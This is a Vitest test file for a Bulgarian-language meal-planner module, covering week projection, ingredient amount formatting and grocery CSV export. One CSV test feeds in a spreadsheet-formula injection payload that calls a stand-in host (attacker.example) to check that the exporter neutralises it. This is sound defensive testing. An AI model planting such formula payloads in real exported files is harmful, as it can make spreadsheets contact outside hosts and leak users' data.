import { describe, expect, it } from "vitest";
import { dateForDay, groceryCsv, projectWeek } from "../lib/mealPlanView";

describe("Weekly planner projection", () => {
  it("binds meal recipe ids to titles, instructions, and day offsets", () => {
    const days = projectWeek({
      recipes: [{ id: "r1", name: "Зеленчукова супа", prepMinutes: 25, steps: ["Измийте", "Сварете"] }],
      days: [{ day: 0, meals: [{ mealType: "lunch", recipeId: "r1" }] }, { day: 1, meals: [] }],
    });
    expect(days).toHaveLength(2);
    expect(days[0]?.meals[0]).toMatchObject({ kind: "lunch", title: "Зеленчукова супа", minutes: 25 });
    expect(dateForDay("2026-12-31", 1)).toBe("2027-01-01");
  });
  it("reads production-persisted snake_case menu recipe fields", () => {
    const days = projectWeek({
      recipes: [{ id: "r2", name: "Печени зеленчуци", prep_minutes: 18, steps: ["Измийте", "Изпечете"] }],
      days: [{ day: 0, meals: [{ meal_type: "dinner", recipe_id: "r2" }] }],
    });
    expect(days[0]?.meals[0]).toEqual({
      recipeId: "r2", kind: "dinner", title: "Печени зеленчуци", minutes: 18, steps: ["Измийте", "Изпечете"],
    });
  });
  it("does not render unrecognized or missing recipe data as unsafe HTML", () => {
    expect(projectWeek(null)).toEqual([]);
    expect(projectWeek({ days: [{}], recipes: [] })).toEqual([]);
    expect(projectWeek({ days: [{day:0, meals:[{recipeId:"absent"}]}], recipes:[] })[0]?.meals[0]?.title)
      .toBe("Рецептата не е налична");
  });
  it("keeps eggs in pieces and labels legacy vegetable piece weights as approximations", () => {
    const source = {
      recipes: [{
        id: "r-count", name: "Печени зеленчуци и яйца", steps: ["Сварете яйцата"],
        ingredients: [
          { ingredient_id: "eggs", name: "Яйца", quantity_household: 3, unit: "pc" },
          { ingredient_id: "potatoes", name: "Картофи", quantity_household: 2, unit: "pc" },
          { ingredient_id: "carrots", name: "Моркови", quantity_household: 5, unit: "pc" },
          { ingredient_id: "rice", name: "Ориз", quantity_household: 200, unit: "g" },
          { ingredient_id: "unknown_item", name: "Друг продукт", quantity_household: 2, unit: "pc" },
          { ingredient_id: "unknown_weight", name: "Непълен продукт", quantity_household: null, unit: "g" },
        ],
        add_ons: [{
          diet: "omnivore", note: "За останалата част от семейството",
          ingredients: [{ ingredient_id: "eggs", name: "Яйца", quantity_household: 2, unit: "pc" }],
        }],
      }],
      days: [{ day: 0, meals: [{ meal_type: "dinner", recipe_id: "r-count" }] }],
    };
    const before = JSON.stringify(source);
    const meal = projectWeek(source)[0]?.meals[0];
    expect(meal?.ingredients).toEqual([
      { name: "Яйца", amount: "3 бр.", approximate: false },
      { name: "Картофи", amount: "2 бр. (≈ 360 г)", approximate: true },
      { name: "Моркови", amount: "5 бр. (≈ 400 г)", approximate: true },
      { name: "Ориз", amount: "200 г", approximate: false },
      { name: "Друг продукт", amount: "2 бр.", approximate: false },
      { name: "Непълен продукт", amount: "количество не е налично", approximate: false },
    ]);
    expect(meal?.addOns).toEqual([{
      diet: "omnivore", note: "За останалата част от семейството",
      ingredients: [{ name: "Яйца", amount: "2 бр.", approximate: false }],
    }]);
    expect(JSON.stringify(source)).toBe(before);
  });
  it("does not fabricate quantities where a saved recipe has no ingredient records", () => {
    const days = projectWeek({
      recipes: [{ id: "r-no-quantity", name: "Супа" }],
      days: [{ day: 0, meals: [{ recipe_id: "r-no-quantity" }] }],
    });
    expect(days[0]?.meals[0]?.ingredients).toBeUndefined();
    expect(days[0]?.meals[0]?.addOns).toBeUndefined();
  });
  it("quotes CSV fields, adds a UTF-8 BOM and prevents spreadsheet formulas", () => {
    const result = groceryCsv([{
      display_name: '=IMPORTXML("https://attacker.example","x")', quantity_needed: 3,
      unit: "pc", packs: 1, cost_eur: 2.5, checked: false, price_source: "scraper",
    }]);
    expect(result.startsWith("\uFEFF")).toBe(true);
    expect(result).toContain("'=IMPORTXML");
    expect(result).toContain('""https://attacker.example""');
    expect(result).toContain('"2.5"');
    expect(result).toContain("\r\n");
  });
  it("treats spreadsheet-style operator prefixes as formulas", () => {
    const csv = groceryCsv([{display_name: "  +SUM(1)",quantity_needed:1,unit:"pc",packs:1,cost_eur:1,checked:true,price_source:"baseline"}]);
    expect(csv).toContain('\"\'  +SUM(1)\"');
  });
});
